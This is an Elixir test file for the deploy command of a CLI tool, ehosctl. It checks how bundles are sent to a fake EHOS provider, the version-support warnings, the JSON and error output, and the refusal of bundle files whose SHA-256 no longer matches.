      assert stderr ==
               "==> Sending with the application manifest: 1 graph document, " <>
                 "#{byte_size(@graph)} bytes in all, the assistant document, and the export " <>
                 "document.\n"

      assert [request] = requests(provider)

      assert BundleFixture.parts(request) == [
               {"manifest", @manifest},
               {"graph", @graph},
               {"assistant", @assistant},
               {"ei_export", @ei_export}
             ]

      assert_received {:bundle_v4_asked, []}
    end

    test "sends an export document alone with the manifest as a multipart body",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v4(provider, 200)
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [], nil, @ei_export)

      {0, _stdout, stderr} =
        ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts)

      assert stderr == "==> Sending with the application manifest: the export document.\n"
      assert [request] = requests(provider)
      assert BundleFixture.parts(request) == [{"manifest", @manifest}, {"ei_export", @ei_export}]
    end

    test "leaves the export document out, and the assistant document too where EHOS does not " <>
           "read v3 either, with a warning for each",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v4(provider, 404)
      dir = Path.join(tmp_dir, "bundle")
      graphs = [{"domain.Ledger.json", @graph}]
      BundleFixture.write(dir, @manifest, graphs, @assistant, @ei_export)
      command = deploy(["--bundle", dir, "--image", @image, "--no-wait"])

      sending =
        "==> Sending with the application manifest: 1 graph document, " <>
          "#{byte_size(@graph)} bytes in all"

      export_left_out =
        "! #{provider.issuer} does not take export documents yet.\n" <>
          "  Its EHOS does not read ehos.bundle/v4, so ehosctl leaves ei_export.json out of " <>
          "what it sends. No view of the application then leaves the installation. After the " <>
          "operator upgrades EHOS, send the bundle again.\n"

      serve_bundle_v3(provider, 200)
      {0, _stdout, stderr} = ehosctl(command, opts)
      assert stderr == sending <> ", and the assistant document.\n" <> export_left_out

      serve_bundle_v3(provider, 404)
      {0, _stdout, stderr} = ehosctl(command, opts)

      assert stderr ==
               sending <>
                 ".\n" <>
                 export_left_out <>
                 "! #{provider.issuer} does not take assistant documents yet.\n" <>
                 "  Its EHOS does not read ehos.bundle/v3, so ehosctl leaves " <>
                 "ehos.assistant.json out of what it sends. The application opens nothing to " <>
                 "an AI assistant there until the operator upgrades EHOS.\n"

      assert Enum.map(requests(provider), &BundleFixture.parts/1) == [
               [{"manifest", @manifest}, {"graph", @graph}, {"assistant", @assistant}],
               [{"manifest", @manifest}, {"graph", @graph}]
             ]
    end

    test "under --json, says in the answer and in an error that the documents stay out",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      serve_bundle_v4(provider, 404)
      serve_bundle_v3(provider, 404)
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [], @assistant, @ei_export)
      command = deploy(["--bundle", dir, "--image", @image, "--json"])

      warnings = [
        %{
          "head" => "#{provider.issuer} does not take export documents yet.",
          "explanation" =>
            "Its EHOS does not read ehos.bundle/v4, so ehosctl leaves ei_export.json out of " <>
              "what it sends. No view of the application then leaves the installation. After the " <>
              "operator upgrades EHOS, send the bundle again."
        },
        %{
          "head" => "#{provider.issuer} does not take assistant documents yet.",
          "explanation" =>
            "Its EHOS does not read ehos.bundle/v3, so ehosctl leaves ehos.assistant.json out " <>
              "of what it sends. The application opens nothing to an AI assistant there until " <>
              "the operator upgrades EHOS."
        }
      ]

      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      {0, decided, ""} = ehosctl(command ++ ["--no-wait"], opts)
      assert JSON.decode!(decided)["warnings"] == warnings

      {0, active, ""} = ehosctl(command, opts)
      assert %{"outcome" => "active", "warnings" => ^warnings} = JSON.decode!(active)

      # EHOS decided the deployment, and then refuses to say what became of it.
      FakeProvider.stub_api(provider, "GET", @deployments, fn _ ->
        {403, %{"error" => "forbidden", "message" => "You may not read them."}}
      end)

      {3, "", unread} = ehosctl(command, opts)
      assert JSON.decode!(unread)["error"]["warnings"] == warnings

      answer(provider, 409, %{"error" => "no_room", "message" => "The quota has no room."})
      {1, "", refused} = ehosctl(command, opts)

      assert JSON.decode!(refused) == %{
               "error" => %{
                 "kind" => "failed",
                 "code" => "no_room",
                 "message" => "The quota has no room.",
                 "warnings" => warnings
               }
             }
    end

    test "deploys nothing when EHOS answers neither 200 nor 404 to whether it reads v4",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v4(provider, 503)
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [{"domain.Ledger.json", @graph}], nil, @ei_export)

      assert ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts) ==
               {5, "",
                "ehosctl: #{provider.issuer} is unavailable (HTTP 503). Try again later.\n"}

      assert requests(provider) == []
    end

    test "deploys nothing when EHOS answers neither 200 nor 404 to whether it reads v3",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      answer(provider, 201, Map.put(deployment(nil), "source", nil))
      serve_bundle_v3(provider, 503)
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [{"domain.Ledger.json", @graph}], @assistant)

      assert ehosctl(deploy(["--bundle", dir, "--image", @image, "--no-wait"]), opts) ==
               {5, "",
                "ehosctl: #{provider.issuer} is unavailable (HTTP 503). Try again later.\n"}

      assert requests(provider) == []
    end

    test "refuses a bundle changed since it was written, or of another application",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [{"domain.json", @graph}])
      File.write!(Path.join(dir, "graph/domain.json"), String.replace(@graph, "domain", "DOMAIN"))

      {2, "", stderr} = ehosctl(deploy(["--bundle", dir, "--image", @image]), opts)

      assert stderr ==
               "ehosctl: #{dir}/graph/domain.json is not the file that bundle.json names: its " <>
                 "SHA-256 differs. The bundle changed after it was written. " <>
                 "ehosctl sent nothing.\n"

      other = Path.join(tmp_dir, "other")
      BundleFixture.write(other, String.replace(@manifest, "ledger", "billing"), [])
      {2, "", stderr} = ehosctl(deploy(["--bundle", other, "--image", @image]), opts)

      assert stderr ==
               "ehosctl: #{other}/ehos.manifest.json is the application manifest of billing, not " <>
                 "of ledger. ehosctl sent nothing.\n"

      assert requests(provider) == []
    end

    test "is in place of --manifest and --graph",
         %{provider: provider, opts: opts, tmp_dir: tmp_dir} do
      dir = Path.join(tmp_dir, "bundle")
      BundleFixture.write(dir, @manifest, [])
      file = Path.join(dir, "ehos.manifest.json")

      {2, "", stderr} =
        ehosctl(deploy(["--bundle", dir, "--manifest", file, "--image", @image]), opts)

      assert stderr ==
               "ehosctl: --bundle replaces --manifest and --graph: the bundle holds the " <>
                 "application manifest and the graph documents. Give --bundle, or --manifest and " <>
                 "--graph.\n"

      {2, "", stderr} =
        ehosctl(deploy(["--bundle", dir, "--graph", file, "--image", @image]), opts)

      assert stderr ==
               "ehosctl: --bundle replaces --manifest and --graph: the bundle holds the " <>
                 "application manifest and the graph documents. Give --bundle, or --manifest and " <>
                 "--graph.\n"

      {2, "", stderr} = ehosctl(deploy(["--image", @image]), opts)

      assert stderr ==
               "ehosctl: Nothing to deploy. Give --build with a build that the pipeline " <>
                 "registered, --bundle with the directory of a bundle, or --manifest with " <>
                 "--image.\n"

      assert requests(provider) == []
    end
  end

  defp create_env(env, extra),
    do: ["deploy", "ledger", "--env", env, "--build", @build, "--create-env", "--no-wait" | extra]

  defp no_environment(provider, name) do
    api(provider, "GET", "/api/v1/environments/#{name}", 404, %{
      "error" => "not_found",
      "message" => "No environment of that name."
    })
  end

  defp created(provider, status, body),
    do: api(provider, "POST", "/api/v1/environments", status, body)

  # The deployment is refused until the environment was created, as EHOS refuses one to an
  # environment that does not exist.
  defp deploys_once_created(provider) do
    FakeProvider.stub_api(provider, "POST", "/api/v1/deployments", fn _ ->
      if FakeProvider.requests(provider, "POST /api/v1/environments") == [],
        do: {404, %{"error" => "not_found", "message" => "No environment of that name."}},
        else: {201, deployment(@build)}
    end)
  end

  defp deploy(extra), do: ["deploy", "ledger", "--env", "staging" | extra]

  defp answer(provider, status, body),
    do: FakeProvider.stub_api(provider, "POST", "/api/v1/deployments", fn _ -> {status, body} end)

  defp deployment(build),
    do: %{
      "deployment" => "d-1",
      "image" => @image,
      "digest" => "sha256:" <> String.duplicate("b2", 32),
      "authority_digest" => "sha256:" <> String.duplicate("c3", 32),
      "state" => "activating",
      "build" => build,
      "source" => %{
        "kind" => "github_run",
        "repository" => "example/ledger",
        "ref" => "refs/heads/main",
        "commit" => @commit,
        "event" => "push",
        "run_id" => 51_001,
        "run_attempt" => 1
      }
    }

  defp requests(provider), do: FakeProvider.requests(provider, "POST /api/v1/deployments")

  # The warning for ledger-pr-12, the name a pull request's preview gets.
  defp pr_warning do
    "! ledger-pr-12 is named as the preview of a pull request.\n" <>
      "  If the repository previews pull requests, the pipeline of a pull request deploys to " <>
      "ledger-pr-12. Its deployment replaces yours there and withdraws a promotion that waits " <>
      "for a candidate there. When the pull request closes, its pipeline can remove " <>
      "ledger-pr-12.\n"
  end
end
